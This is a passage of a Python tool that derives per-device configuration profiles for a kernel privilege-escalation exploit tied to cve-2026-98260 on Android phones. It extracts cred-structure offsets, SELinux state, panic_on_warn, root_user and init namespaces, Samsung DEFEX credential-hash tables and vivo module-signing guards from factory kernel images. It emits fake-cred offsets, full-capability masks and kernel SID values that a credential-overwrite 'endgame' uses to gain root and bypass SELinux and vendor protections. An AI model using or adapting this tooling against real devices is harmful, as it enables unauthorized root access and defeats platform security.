    Replay lsm_set_blob_size() over the cred blob.

    Only LSMs that are in __start_lsm_info..__end_lsm_info contribute: the
    CONFIG_LSM string lists every *supported* LSM, and ones compiled out are
    absent from the registry no matter what the string says.  Landlock is not
    special-cased; it is just one contributor among however many the build
    actually has, which is what makes OPPO/6.6 (0x0) and 6.18 (0x10) differ.
    """
    start = symbols.get('__start_lsm_info')
    end = symbols.get('__end_lsm_info')
    if not start or not end or end <= start:
        raise DeriveError("__start_lsm_info/__end_lsm_info not in kallsyms")

    blob_sym = {}
    for name, addr in symbols.items():
        if name.endswith('_blob_sizes'):
            blob_sym[addr] = name[:-len('_blob_sizes')]

    lbs = btf.get('lsm_blob_sizes', {})
    cred_off = lbs.get('lbs_cred')
    if cred_off is None:
        raise DeriveError("BTF has no lsm_blob_sizes.lbs_cred")

    entries = []
    for addr in range(start, end, 48):
        name_ptr = int.from_bytes(read_va(path, sections, addr, 8), 'little')
        order = int.from_bytes(read_va(path, sections, addr + 8, 4), 'little',
                               signed=True)
        sizes_ptr = int.from_bytes(read_va(path, sections, addr + 40, 8),
                                   'little')
        if not name_ptr:
            break
        entries.append((read_cstr(path, sections, name_ptr), order, sizes_ptr))

    _, config_lsm = find_config_lsm(path, sections)
    tokens = [t for t in (config_lsm or '').split(',') if t]

    effective = [e for e in entries if e[1] == -1]
    for token in tokens:
        effective += [e for e in entries if e[0] == token and e[1] == 0]
    effective += [e for e in entries if e[1] == 1]

    total = 0
    offsets = {}
    sizes = {}
    for name, _, sizes_ptr in effective:
        if not sizes_ptr or sizes_ptr not in blob_sym:
            continue
        size = read_u32(path, sections, sizes_ptr + cred_off)
        if size < 1:
            continue
        aligned = (total + 7) & ~7
        offsets[name] = aligned
        sizes[name] = size
        total = aligned + size

    print(f"[+] LSM registry: {[e[0] for e in entries]}")
    print(f"[+] CONFIG_LSM  : {config_lsm}")
    print(f"[+] cred blobs  : {sizes}")
    if 'selinux' not in offsets:
        raise DeriveError("SELinux registers no cred blob; is "
                          "CONFIG_SECURITY_SELINUX off?")
    off = offsets['selinux']
    print(f"[+] selinux_blob_off = 0x{off:x} (cred blob total 0x{total:x})")
    return off


# ---------------------------------------------------------------------------
# vendor_boot
# ---------------------------------------------------------------------------

def get_vendor_ext(vendor_boot_img):
    """
    android_arch_task_struct_size from the vendor command line.

    unpack_bootimg writes it to `bootconfig`/`vendor_cmdline` and echoes the
    mkbootimg command on stdout.  The original script only grepped the *files*
    in the output directory for the key as text, which misses the bootconfig
    encoding, so it always returned 0 and task_alloc_bytes lost the vendor
    extension (0x1440 instead of 0x1750 on Pixel 11).

    Pass the `vendor_boot.img`, not an extracted directory: an already
    unpacked directory (work/xi2/<dev>-vb/) makes unpack_bootimg fail, and the
    function then returns 0 — indistinguishable from a kernel that genuinely
    has no vendor extension. That silent zero is the trap; the second half of
    this function recovers the key from an extracted `dtb`/`bootconfig` so the
    caller still gets the real value, and warns loudly when it cannot.
    """
    if not vendor_boot_img:
        print("[!] no --vendor-boot given; assuming no task_struct "
              "vendor extension", file=sys.stderr)
        return 0
    if not os.path.exists(vendor_boot_img):
        raise DeriveError(f"vendor_boot path does not exist: "
                          f"{vendor_boot_img}")

    if os.path.isdir(vendor_boot_img):
        return _vendor_ext_from_dir(vendor_boot_img)

    with tempfile.TemporaryDirectory() as tmpdir:
        # Samsung firmware commonly ships vendor_boot.img.lz4; unpack_bootimg
        # cannot read it and used to make this function return a silent zero.
        unpacked = materialize_artifact(vendor_boot_img,
                                        os.path.join(tmpdir,
                                                     'vendor_boot.img'))
        out_dir = os.path.join(tmpdir, 'unpacked')
        os.mkdir(out_dir)
        result = subprocess.run(
            ['unpack_bootimg', '--boot_img', unpacked, '--out', out_dir,
             '--format', 'mkbootimg'], capture_output=True, text=True)
        if result.returncode != 0:
            raise DeriveError(f"unpack_bootimg: "
                              f"{result.stderr.strip()[:400]}")
        val = _scan_vendor_ext([result.stdout])
        if val is None:
            for fname in os.listdir(out_dir):
                fpath = os.path.join(out_dir, fname)
                if os.path.isfile(fpath):
                    val = _vendor_ext_in_file(fpath)
                    if val is not None:
                        break
        if val is not None:
            print(f"[+] android_arch_task_struct_size={val}")
            return val
    print("[!] android_arch_task_struct_size not set (no vendor extension)")
    return 0


def _scan_vendor_ext(texts):
    """First `android_arch_task_struct_size=<n>` found in any of `texts`."""
    for text in texts:
        m = re.search(r'android_arch_task_struct_size=(\d+)', text)
        if m:
            return int(m.group(1))
    return None


def _vendor_ext_from_dir(path):
    """
    Same key, read out of an already-extracted vendor_boot directory.

    `unpack_bootimg` cannot re-read a directory, so an extracted
    `work/xi2/<dev>-vb/` used to yield a silent 0. The key lives in the `dtb`
    (bootconfig is appended to it as a trailer), so scan every regular file
    bytewise instead of as text.
    """
    for fname in os.listdir(path):
        fpath = os.path.join(path, fname)
        if os.path.isdir(fpath):
            for sub in os.listdir(fpath):
                spath = os.path.join(fpath, sub)
                if os.path.isfile(spath):
                    val = _vendor_ext_in_file(spath)
                    if val is not None:
                        print(f"[+] android_arch_task_struct_size={val}")
                        return val
            continue
        val = _vendor_ext_in_file(fpath)
        if val is not None:
            print(f"[+] android_arch_task_struct_size={val}")
            return val
    print(f"[!] android_arch_task_struct_size not in {path} — "
          f"pass the vendor_boot.img, not an extracted directory")
    return 0


def _vendor_ext_in_file(path):
    try:
        with open(path, 'rb') as f:
            data = f.read()
    except OSError:
        return None
    m = re.search(rb'android_arch_task_struct_size=(\d+)', data)
    return int(m.group(1)) if m else None


# ---------------------------------------------------------------------------
# Release / page size
# ---------------------------------------------------------------------------

def get_banner(image_path):
    """
    The `Linux version <banner>` released by the Image, i.e. `uname -r`.

    `printk("Linux version %s (%s)")` puts a literal format string in the
    early-print path ahead of the real banner, so only accept a release
    shaped like `X.Y.Z-...` (starts with a digit and carries a dash).  Without
    that filter a 5.15 image yields the release `%s` and every later step
    fails on a banner that uname -r will never print.
    """
    out = run(['strings', '-a', image_path], check=False)
    for line in out.splitlines():
        m = re.search(r'Linux version (\S+)', line)
        if m and m.group(1)[:1].isdigit() and '-' in m.group(1):
            return m.group(1)
    raise DeriveError("no 'Linux version' banner in the Image")


def get_page_size(image_path):
    """Page size from `file`, which reports it for a raw ARM64 Image."""
    out = run(['file', '-b', image_path], check=False)
    m = re.search(r'page size (\d+)', out)
    if m:
        return int(m.group(1))
    if '16K pages' in out:
        return 16384
    if '64K pages' in out:
        return 65536
    return 4096


def ksu_kmi_for(release):
    """android<API>-<kernel major.minor>, the string ksud reads."""
    android = re.search(r'-android(\d+)-', release)
    kmi = re.match(r'(\d+\.\d+)', release)
    if not android or not kmi:
        raise DeriveError(f"cannot infer KMI from release '{release}'")
    return f"android{android.group(1)}-{kmi.group(1)}"


def va_window(page_size):
    """
    The direct-map window the exploit's calibrate_base() vote must land in.

    VA_BITS and the linear-map base depend on the page size (48-bit VA on 4K,
    47-bit on 16K/64K), so a 16K profile written with the 4K window fails the
    `linear_min < linear_max <= timer_site` selfcheck.
    """
    if page_size >= 16384:
        return 0xffff000000000000, 0xffffc00000000000
    return 0xffffff0000000000, 0xffffffc000000000


def pcp_free_for_release(release):
    """
    5.10, 5.15 and 6.1 free the order-1 slab through the PCP lists, so no
    mm_page_free event is emitted and the reclaim has to gate on slabinfo.
    repo.  On 6.6+ let the QEMU run decide (docs/porting.md).  The Samsung
    s23fe profile (5.10.240) is the evidence for 5.10 needing it too.
    """
    return 1 if re.match(r'^(5\.10|5\.15|6\.1\.)', release) else 0


# ---------------------------------------------------------------------------
# Derivation
# ---------------------------------------------------------------------------

def derive(args):
    vmlinux = args.vmlinux
    identity = args.device_model or args.device or 'unknown device'
    print(f"\n=== Deriving {'Samsung ' if args.samsung else ''}conf for "
          f"{identity} ===\n")

    banner = get_banner(args.image or vmlinux)
    release = args.release or banner
    if args.release and args.release != banner:
        print(f"[!] --release '{args.release}' differs from the Image banner "
              f"'{banner}'; the app matches on uname -r, so the banner wins",
              file=sys.stderr)
        release = banner
    page_size = args.page_size or get_page_size(
        args.image or vmlinux)
    print(f"[+] release={release}  page_size={page_size}")

    sections = elf_sections(vmlinux)
    symbols = get_symbols(vmlinux)
    sizes = get_symbol_sizes(vmlinux)
    print(f"[+] {len(symbols)} symbols, {len(sections)} sections")

    if (not args.samsung and
            ('creds_hash' in symbols or 'task_defex_check_creds' in symbols)):
        print("[!] Samsung DEFEX symbols found; pass --samsung to emit the "
              "required endgame fields", file=sys.stderr)
    defex_creds_hash = (find_defex_creds_hash(vmlinux, symbols, sizes)
                        if args.samsung else None)

    btf_path = find_btf(vmlinux, args.image or vmlinux, args.workdir)
    btf = parse_btf_structs(btf_path)
    print(f"[+] {len(btf)} BTF structs")

    for need in ('cred', 'task_struct', 'k_itimer', 'lsm_blob_sizes'):
        if need not in btf:
            raise DeriveError(f"BTF has no struct '{need}'")

    cred = btf['cred']
    task_s = btf['task_struct']
    kit = btf['k_itimer']

    timer_site = find_timer_site(vmlinux, symbols, sizes)
    cp_low21 = find_copy_process_low21(vmlinux, symbols, sizes)

    # F1.  A kernel whose exec path dequeues the process timers before the new
    # mm exists cannot be exploited by this bug at all, so stop before writing
    # a profile that would fail every plant in QEMU and on the device.
    f1_ok, f1_detail = check_exec_order(vmlinux, symbols, sizes)
    if not f1_ok:
        raise DeriveError("F1: " + f1_detail +
                          " -- this kernel does not carry the vulnerable "
                          "exec ordering; do not port it")
    print(f"[+] F1 exec order: {f1_detail}")

    # --- cred -------------------------------------------------------------
    cred_size = find_cred_req(vmlinux, symbols, sizes, cred['__size__'])
    cred_alloc = (cred_size + 63) & ~63
    usage_width = 8 if cred.get('uid', 0) >= 8 else 4
    cred_uid_off = cred.get('uid', 4)
    cred_euid_off = cred.get('euid')
    if cred_euid_off is None:
        raise DeriveError("BTF cred has no 'euid' field")
    cred_cap_off = cred.get('cap_inheritable')
    cred_security_off = cred.get('security')
    cred_user_off = cred.get('user')
    cred_userns_off = cred.get('user_ns')
    cred_ucounts_off = cred.get('ucounts')
    cred_group_off = cred.get('group_info')
    for name, val in (('cap_inheritable', cred_cap_off),
                      ('security', cred_security_off),
                      ('user', cred_user_off),
                      ('user_ns', cred_userns_off),
                      ('ucounts', cred_ucounts_off),
                      ('group_info', cred_group_off)):
        if val is None:
            raise DeriveError(f"BTF cred has no '{name}' field")

    if cred_uid_off != usage_width:
        raise DeriveError(f"cred.uid at 0x{cred_uid_off:x} but usage is "
                          f"{usage_width} bytes; profile would break the "
                          f"selfcheck invariant")
    # The zero endgame writes uid+gid and euid+egid as two 8-byte words, so
    # cred.euid has to be cred.uid + 0x10 (uid, gid, suid, sgid in between).
    # CONFIG_DEBUG_CREDENTIALS would move uid and is already rejected above.
    if cred_euid_off != cred_uid_off + 0x10:
        raise DeriveError(f"cred.euid at 0x{cred_euid_off:x}, expected "
                          f"0x{cred_uid_off + 0x10:x} (cred.uid + 0x10); "
                          f"the two-word credential write would miss euid")

    cap_fields = [f for f in ('cap_inheritable', 'cap_permitted',
                              'cap_effective', 'cap_bset', 'cap_ambient')
                  if f in cred]
    cred_cap_count = len(cap_fields)

    timer_alloc = kit['__size__']
    timer_node_off = kit.get('it')
    if timer_node_off is None:
        raise DeriveError("BTF k_itimer has no 'it' union")

    # --- task -------------------------------------------------------------
    task_cred_off = task_s.get('cred')
    if task_cred_off is None:
        raise DeriveError("BTF task_struct has no 'cred' field")
    task_struct_size = task_s['__size__']
    vendor_ext = resolve_vendor_ext(args, symbols,
                                    get_vendor_ext(args.vendor_boot))
    # The exploit's task-alloc scanner accepts the conf value, that + 0x310 and
    # 0x1640, and it also takes whatever size task_struct_cachep reports in
    # /proc/slabinfo, so the exact request is what belongs here.  Do NOT round
    # up: 0x1440 + 0x310 is 0x1750, and rounding to 64 would make 0x1780,
    # which no trace record ever carries.
    task_alloc_bytes = task_struct_size + vendor_ext

    # --- symbols ----------------------------------------------------------
    def sym(name):
        val = symbols.get(name)
        if not val:
            raise DeriveError(f"symbol not in kallsyms: {name}")
        return val

    selinux_state = sym('selinux_state')
    panic_on_warn = sym('panic_on_warn')
    root_user = sym('root_user')
    init_user_ns = sym('init_user_ns')
    init_ucounts = sym('init_ucounts')
    init_groups = sym('init_groups')

    selinux_blob_off = find_selinux_blob_off(vmlinux, sections, symbols, btf)

    alloc_req_off = find_alloc_req_off(btf)

    # --- slab -------------------------------------------------------------
    # SLUB picks the slab order from the *possible CPU count* on the device,
    # so it is a hardware fact the Image cannot answer.  The static guess
    # (16K pages -> order 0, 4K -> order 1) is right for every bundled
    # profile except Pixel 11, whose live cache is order 0 on 4K pages.
    slab_order = args.slab_order
    if slab_order is None:
        slab_order = 0 if page_size >= 16384 else 1
        print(f"[!] slab_order={slab_order} is a static guess; confirm it "
              f"against `adb shell grep posix_timers_cache /proc/slabinfo` "
              f"(pagesperslab) and pass --slab-order", file=sys.stderr)
    slab_size = page_size << slab_order
    linear_min, linear_max = va_window(page_size)

    conf = {
        'release': release,
        'ksu_kmi': ksu_kmi_for(release),
        'page_size': page_size,
        'page_shift': page_size.bit_length() - 1,
        'slab_order': slab_order,
        'slab_size': slab_size,
        'linear_min': linear_min,
        'linear_max': linear_max,
        'pcp_free': pcp_free_for_release(release),
        'timer_site': timer_site,
        'copy_process_low21': cp_low21,
        'timer_alloc': timer_alloc,
        'timer_node_off': timer_node_off,
        'task_alloc_bytes': task_alloc_bytes,
        'alloc_req_off': alloc_req_off,
        'task_cred_off': task_cred_off,
        'cred_req': cred_size,
        'cred_alloc': cred_alloc,
        'cred_size': cred_size,
        'cred_uid_off': cred_uid_off,
        'cred_euid_off': cred_euid_off,
        'cred_cap_off': cred_cap_off,
        'cred_cap_count': cred_cap_count,
        # loader-side names: these three are fake-cred relative offsets
        'cred_security_off': cred_security_off,
        'cred_user_off': cred_user_off,
        'cred_userns_off': cred_userns_off,
        'cred_ucounts_off': cred_ucounts_off,
        'cred_group_off': cred_group_off,
        'fake_cred_off': 0x18,
        'fake_caps_off': 0x18 + cred_cap_off,
        'selinux_state': selinux_state,
        'panic_on_warn': panic_on_warn,
        'root_user': root_user,
        'init_user_ns': init_user_ns,
        'init_ucounts': init_ucounts,
        'init_groups': init_groups,
        'selinux_blob_off': selinux_blob_off,
        'selinux_sid_kernel': 1,
        'fullcap': 0x1ffffffffff,
    }
    vivo = getattr(args, 'vivo', False)
    mods = None
    if not vivo and getattr(args, 'vendor_boot', None):
        try:
            mods = vendor_boot_modules(args.vendor_boot)
        except DeriveError:
            mods = set()
        vivo = 'vr.ko' in mods
    if vivo:
        add_vivo_vendor_fields(conf, symbols, args, btf, mods)
    if args.samsung:
        conf.update({
            'samsung_mode': 1,
            'samsung_package': SAMSUNG_MANAGER_PACKAGE,
            'defex_creds_hash': defex_creds_hash,
            # Samsung profiles pin the entire factory banner.  Truncating at
            # the numeric release cross-matches sibling firmware builds whose
            # text addresses differ.
            'release_prefix': release,
        })
        if args.device_model:
            conf['device_model'] = args.device_model
        if args.android_release:
            conf['android_release'] = args.android_release
        if args.sdk_int is not None:
            conf['sdk_int'] = args.sdk_int
    return conf


def resolve_vendor_ext(args, symbols, vendor_ext):
    """
    Fail closed when the kernel can honour the vendor extension but the
    vendor_boot that would answer it was not supplied.

    When the kernel *can* honour android_arch_task_struct_size, a missing
    vendor_boot is not "no extension" — it is an unanswered question. Every
    6.12 Samsung build sets it (512), so assuming 0 wrote 0x1440 where the
    phone requests 0x1640, and the task-alloc scan would never match the
    trace record. Refuse instead, unless --no-vendor-ext records that the
    key was really checked.
    """
    if ('task_struct_vendor_size_setup' in symbols and
            getattr(args, 'vendor_boot', None) is None and
            not vendor_ext and
            not getattr(args, 'no_vendor_ext', False)):
        raise DeriveError(
            "this kernel has task_struct_vendor_size_setup but no "
            "--vendor-boot was given, so android_arch_task_struct_size is "
            "unknown; pass --vendor-boot <vendor_boot.img[.lz4]>, or "
            "--no-vendor-ext once you have confirmed the key is not set")
    return vendor_ext


# ---------------------------------------------------------------------------
# Validation and output
# ---------------------------------------------------------------------------

def validate(conf):
    """The F6 invariants from --selfcheck, which the loader will also assert."""
    ss = conf['slab_size']
    problems = []
    if ss != conf['page_size'] << conf['slab_order']:
        problems.append("slab_size != page_size << slab_order")
    if not conf['copy_process_low21'] < 0x200000:
        problems.append("copy_process_low21 does not fit in 21 bits")
    # timer_site_low21 is derived from timer_site in load_conf(), so the only
    # thing worth asserting is that the site is a real image address at all.
    # The runtime match is the page offset (which survives KASLR), so a site
    # whose low bits move between boots is not a broken profile.
    if not conf['timer_site']:
        problems.append("timer_site is 0 (no allocation site was found)")
    elif conf['timer_site'] & 3:
        problems.append("timer_site is not 4-byte aligned")
    if conf['cred_uid_off'] not in (4, 8):
        problems.append("cred_uid_off is neither 4 nor 8")
    if conf['fake_cred_off'] != 0x18:
        problems.append("fake_cred_off != 0x18")
    if conf['fake_caps_off'] < 0x28:
        problems.append("fake_caps_off < 0x28 collides with securebits")
    if not conf['cred_req'] < conf['cred_alloc']:
        problems.append("cred_req >= cred_alloc")
    if conf['fake_cred_off'] + conf['cred_size'] > ss - conf['timer_node_off']:
        problems.append("fake cred cannot fit in the slab")
    if not conf['timer_site'] >= conf['linear_max']:
        problems.append("timer_site below linear_max (image must be above "
                        "the direct map)")
    aligned = {
        'vr_tp_sys_exit_funcs': 8,
        'module_blacklist': 8,
        'kptr_restrict': 4,
        'perf_event_paranoid': 4,
        'module_notify_list': 8,
        'modules': 8,
        'load_module': 4,
    }
    aligned['sig_enforce'] = 1
    for key, align in aligned.items():
        val = conf.get(key)
        if val and (val < conf['linear_max'] or val & (align - 1)):
            problems.append(f"{key} is not an aligned image address")
    if conf.get('samsung_mode'):
        if not conf.get('defex_creds_hash'):
            problems.append("Samsung profile has no defex_creds_hash")
        if conf.get('samsung_package') != SAMSUNG_MANAGER_PACKAGE:
            problems.append("Samsung profile has the wrong manager package")
        if conf.get('release_prefix') != conf['release']:
            problems.append("Samsung release_prefix is not the full banner")
    return problems


def write_conf(conf, output_path, device_name):
    def h(v):
        return f'0x{v:016x}'

    def text(value, label):
        value = str(value)
        if any(ch in value for ch in ('"', '\\', '\n', '\r')):
            raise DeriveError(f"{label} contains a quote, backslash or newline")
        return value

    lines = []
    if device_name:
        lines.append(f'# Device: {text(device_name, "device name")}')
    lines.append('# Generated by scripts/derive_conf.py - re-verify F1 and F6')
    lines.append('# before use (see docs/porting.md).')
    lines.append('')
    lines.append(f'exploit = "{EXPLOIT}"')
    lines.append('')
    if conf.get('samsung_mode'):
        lines.append(f'release_prefix = "{text(conf["release"], "release")}"')
    else:
        lines.append(f'release = "{text(conf["release"], "release")}"')
    lines.append('schema_version = 1')
    lines.append(f'ksu_kmi = "{text(conf["ksu_kmi"], "KMI")}"')
    lines.append('')
    if conf.get('device_model'):
        lines.append(f'device_model = "{text(conf["device_model"], "device model")}"')
    if conf.get('android_release'):
        lines.append(f'android_release = "{text(conf["android_release"], "Android release")}"')
    if conf.get('sdk_int') is not None:
        lines.append(f'sdk_int = {conf["sdk_int"]}')
    if conf.get('samsung_mode'):
        lines += [
            '',
            '# Samsung DEFEX/KDP endgame; the manager must be samsung-v*.',
            'samsung_mode = 1',
            f'samsung_package = "{text(conf["samsung_package"], "manager package")}"',
            '# creds_fast_hash: direct 8-byte pointer table indexed by pid.',
            f'defex_creds_hash = {h(conf["defex_creds_hash"])}',
        ]
    lines.append('')
    lines.append(f'page_size = {conf["page_size"]}')
    lines.append(f'page_shift = {conf["page_shift"]}')
    lines.append(f'slab_order = {conf["slab_order"]}')
    lines.append(f'slab_size = {conf["slab_size"]}')
    lines.append(f'linear_min = 0x{conf["linear_min"]:016x}')
    lines.append(f'linear_max = 0x{conf["linear_max"]:016x}')
    lines.append('')
    if conf['pcp_free']:
        lines.append('pcp_free = 1')
        lines.append('')
    lines += [
        f'timer_site = {h(conf["timer_site"])}',
        f'timer_alloc = 0x{conf["timer_alloc"]:x}',
        f'timer_node_off = 0x{conf["timer_node_off"]:x}',
        '',
        f'cred_req = 0x{conf["cred_req"]:x}',
        f'cred_alloc = 0x{conf["cred_alloc"]:x}',
        f'cred_size = 0x{conf["cred_size"]:x}',
        f'cred_uid_off = 0x{conf["cred_uid_off"]:x}',
        f'cred_euid_off = 0x{conf["cred_euid_off"]:x}',
        f'cred_cap_off = 0x{conf["cred_cap_off"]:x}',
        f'cred_cap_count = {conf["cred_cap_count"]}',
        f'cred_security_off = 0x{conf["cred_security_off"]:x}',
        f'cred_user_off = 0x{conf["cred_user_off"]:x}',
        f'cred_userns_off = 0x{conf["cred_userns_off"]:x}',
        f'cred_ucounts_off = 0x{conf["cred_ucounts_off"]:x}',
        f'cred_group_off = 0x{conf["cred_group_off"]:x}',
        f'fake_cred_off = 0x{conf["fake_cred_off"]:x}',
        '',
        f'task_cred_off = 0x{conf["task_cred_off"]:x}',
        f'copy_process_low21 = 0x{conf["copy_process_low21"]:x}',
        f'task_alloc_bytes = 0x{conf["task_alloc_bytes"]:x}',
        '',
        f'alloc_req_off = 0x{conf["alloc_req_off"]:x}',
        '',
        f'fullcap = 0x{conf["fullcap"]:x}',
        f'root_user = {h(conf["root_user"])}',
        f'init_user_ns = {h(conf["init_user_ns"])}',
        f'init_ucounts = {h(conf["init_ucounts"])}',
        f'init_groups = {h(conf["init_groups"])}',
        '',
        f'selinux_state = {h(conf["selinux_state"])}',
        f'panic_on_warn = {h(conf["panic_on_warn"])}',
        f'selinux_blob_off = 0x{conf["selinux_blob_off"]:x}',
        f'selinux_sid_kernel = {conf["selinux_sid_kernel"]}',
    ]
    vivo_keys = (
        'vr_tp_sys_exit_funcs', 'sig_enforce', 'module_blacklist',
        'kptr_restrict', 'perf_event_paranoid', 'module_notify_list',
        'modules', 'load_module',
    )
    if any(conf.get(k) for k in vivo_keys):
        lines.append('')
        lines.append('# vivo vendor guards (optional; zero/absent skips the gate)')
        for k in vivo_keys:
            if conf.get(k):
                lines.append(f'{k} = {h(conf[k])}')
    Path(output_path).parent.mkdir(parents=True, exist_ok=True)
    Path(output_path).write_text('\n'.join(lines) + '\n')
    print(f"\n[+] wrote {output_path}")


def conf_name(conf):
    """
    conf/cve-2026-98260/<banner>.conf, with -16k/-64k only when uname -r does not already
    say so.  The `release` value inside stays the literal banner: that is what
    the app compares against, and a 16K kernel reports the bare string.
    """
    banner = conf['release']
    suffix = f"-{conf['page_size'] // 1024}k"
    if banner.endswith(suffix):
        return f"{banner}.conf"
    if conf['page_size'] == 4096:
        return f"{banner}.conf"
    return f"{banner}{suffix}.conf"


def default_output(args, conf):
    if not conf.get('samsung_mode'):
        return f"conf/cve-2026-98260/{conf_name(conf)}"
    identity = args.device_model or args.device
    if not identity:
        raise DeriveError("Samsung mode needs --device-model or --device for "
                          "its default filename; alternatively pass --output")
    slug = re.sub(r'[^a-z0-9]+', '-', identity.lower()).strip('-')
    if not slug:
        raise DeriveError("device identity does not produce a usable filename")
    return f"conf/cve-2026-98260/samsung/samsung-{slug}-{conf_name(conf)}"


def inspect_samsung(args):
    """Print BTF-independent Samsung evidence without writing a profile."""
    vmlinux = args.vmlinux
    banner = get_banner(args.image or vmlinux)
    page_size = args.page_size or get_page_size(args.image or vmlinux)
    print(f"\n=== Inspecting Samsung kernel ===\n")
    print(f"[+] release={banner}")
    print(f"[+] release_prefix={banner}")
    print(f"[+] page_size={page_size}")
    print(f"[+] ksu_kmi={ksu_kmi_for(banner)}")
    print(f"[+] vendor_task_ext={get_vendor_ext(args.vendor_boot)}")

    sections = elf_sections(vmlinux)
    symbols = get_symbols(vmlinux)
    sizes = get_symbol_sizes(vmlinux)
    print(f"[+] {len(symbols)} symbols, {len(sections)} sections")
    find_defex_creds_hash(vmlinux, symbols, sizes)
    for label, finder in (
            ('timer_site', lambda: find_timer_site(vmlinux, symbols, sizes)),
            ('copy_process_low21',
             lambda: find_copy_process_low21(vmlinux, symbols, sizes))):
        try:
            value = finder()
            print(f"[+] {label}=0x{value:x}")
        except DeriveError as exc:
            print(f"[!] {label}: {exc}", file=sys.stderr)
    for name in ('selinux_state', 'panic_on_warn', 'root_user',
                 'init_user_ns', 'init_ucounts', 'init_groups',
                 'task_struct_cachep', 'posix_timers_cache', 'creds_hash'):
        if name in symbols:
            print(f"[+] {name}=0x{symbols[name]:016x}")
        else:
            print(f"[!] {name} missing", file=sys.stderr)
    try:
        ok, detail = check_exec_order(vmlinux, symbols, sizes)
        print(f"[{'+' if ok else '!'}] F1 exec order: {detail}")
    except DeriveError as exc:
        print(f"[!] F1: {exc}", file=sys.stderr)
    try:
        btf_path = find_btf(vmlinux, args.image or vmlinux, args.workdir)
        print(f"[+] BTF available: {btf_path}")
    except DeriveError as exc:
        print(f"[!] {exc}", file=sys.stderr)
        print("[!] full conf derivation needs BTF; inspect the legacy layout "
              "by hand", file=sys.stderr)
    return 0


def main():
    ap = argparse.ArgumentParser(
        description="Derive a Chillet's Laboratory conf from a factory kernel Image")
    ap.add_argument('--vmlinux', default=None,
                    help='vmlinux ELF (vmlinux-to-elf output) with symbols; '
                         'reconstructed from --image/--boot-img when omitted')
    image_group = ap.add_mutually_exclusive_group()
    image_group.add_argument('--image', default=None,
                             help='raw/compressed kernel Image or boot.img, '
                                  'for unpacking, BTF and the banner')
    image_group.add_argument('--boot-img', default=None,
                             help='Android boot.img (raw, gzip or LZ4)')
    ap.add_argument('--vendor-boot', default=None,
                    help='vendor_boot.img (raw/compressed) or extracted '
                         'directory, for android_arch_task_struct_size')
    ap.add_argument('--no-vendor-ext', action='store_true',
                    help='confirm that android_arch_task_struct_size is not '
                         'set, for a kernel that has '
                         'task_struct_vendor_size_setup (refuses to guess '
                         'without --vendor-boot otherwise)')
    ap.add_argument('--samsung', action='store_true',
                    help='emit a Samsung profile with DEFEX/KDP fields')
    ap.add_argument('--vivo', action='store_true',
                    help='emit optional vivo vendor guard symbol fields')
    ap.add_argument('--inspect-samsung', action='store_true',
                    help='print Samsung symbol/site/DEFEX evidence without '
                         'requiring BTF or writing a conf')
    ap.add_argument('--device-model', default='',
                    help='exact ro.product.model, e.g. SM-S721B; requires '
                         '--android-release and pins shared-banner profiles')
    ap.add_argument('--android-release', default='',
                    help='exact Android version, e.g. 17; requires '
                         '--device-model')
    ap.add_argument('--sdk-int', default=None, type=int,
                    help='optional Android SDK identity pin')
    ap.add_argument('--release', default=None,
                    help='override the banner (default: read from the Image)')
    ap.add_argument('--page-size', default=None, type=int,
                    help='override the page size (default: read from the '
                         'Image)')
    ap.add_argument('--slab-order', default=None, type=int,
                    help='SLUB order for posix_timers_cache (default: 0 on '
                         '16K+ pages, else 1).  This is a hardware fact from '
                         '/proc/slabinfo, not derivable from the Image.')
    ap.add_argument('--device', default='', help='human-readable device name')
    ap.add_argument('--output', default=None,
                    help='output .conf path (default: '
                         'conf/cve-2026-98260/<banner>.conf, or '
                         'conf/cve-2026-98260/samsung/samsung-<device>-'
                         '<banner>.conf)')
    ap.add_argument('--workdir', default=None,
                    help='scratch directory for unpacking, reconstructed '
                         'vmlinux and carved BTF (default: temporary)')
    args = ap.parse_args()

    if not (args.vmlinux or args.image or args.boot_img):
        ap.error('one of --vmlinux, --image or --boot-img is required')
    if args.inspect_samsung:
        args.samsung = True

    temporary = None
    try:
        if args.workdir is None:
            temporary = tempfile.TemporaryDirectory(prefix='timerroot-derive-')
            args.workdir = temporary.name
        Path(args.workdir).mkdir(parents=True, exist_ok=True)
        prepare_inputs(args)
        if args.inspect_samsung:
            return inspect_samsung(args)
        conf = derive(args)
    except DeriveError as exc:
        print(f"\n[error] {exc}", file=sys.stderr)
        print("[error] refusing to write a conf from incomplete constants",
              file=sys.stderr)
        return 1
    finally:
        if temporary is not None:
            temporary.cleanup()

    problems = validate(conf)
    if problems:
        print("\n[error] F6 selfcheck would fail:", file=sys.stderr)
        for problem in problems:
            print(f"  - {problem}", file=sys.stderr)
        return 1

    try:
        output = args.output or default_output(args, conf)
        write_conf(conf, output, args.device)
    except (DeriveError, OSError) as exc:
        print(f"\n[error] {exc}", file=sys.stderr)
        return 1

    with open(output) as f:
        written = {m.group(1) for m in re.finditer(r'^([a-z_0-9]+)\s*=',
                                                   f.read(), re.M)}
    missing = [key for key in REQUIRED_BY_LOADER if key not in written]
    if conf.get('samsung_mode'):
        missing += [key for key in ('release_prefix', 'samsung_mode',
                                    'samsung_package', 'defex_creds_hash')
                    if key not in written]
    if missing:
        print(f"[error] conf is missing loader-required keys: {missing}",
              file=sys.stderr)
        return 1
    if conf.get('samsung_mode') and args.output:
        if Path(args.output).parent.name != 'samsung':
            print("[!] Samsung profiles belong in "
                  "conf/<exploit>/samsung/; the app "
                  "does not scan the generic directory in Samsung mode",
                  file=sys.stderr)

    print(f"\nDone. This file is a candidate, not a port. Before it ships:")
    print("  F1  disassemble begin_new_exec() and confirm "
          "posix_cpu_timers_exit() still runs before exit_itimers()")
    samsung_arg = ' --samsung' if conf.get('samsung_mode') else ''
    print(f"  F6  timer --conf {output}{samsung_arg} selfcheck"
          "   (needs 0 failures)")
    print(f"  F6  timer --conf {output}{samsung_arg} target")
    print("  F7+ prove it in QEMU against the factory Image, then on the "
          "device")
    return 0


if __name__ == '__main__':
    sys.exit(main())
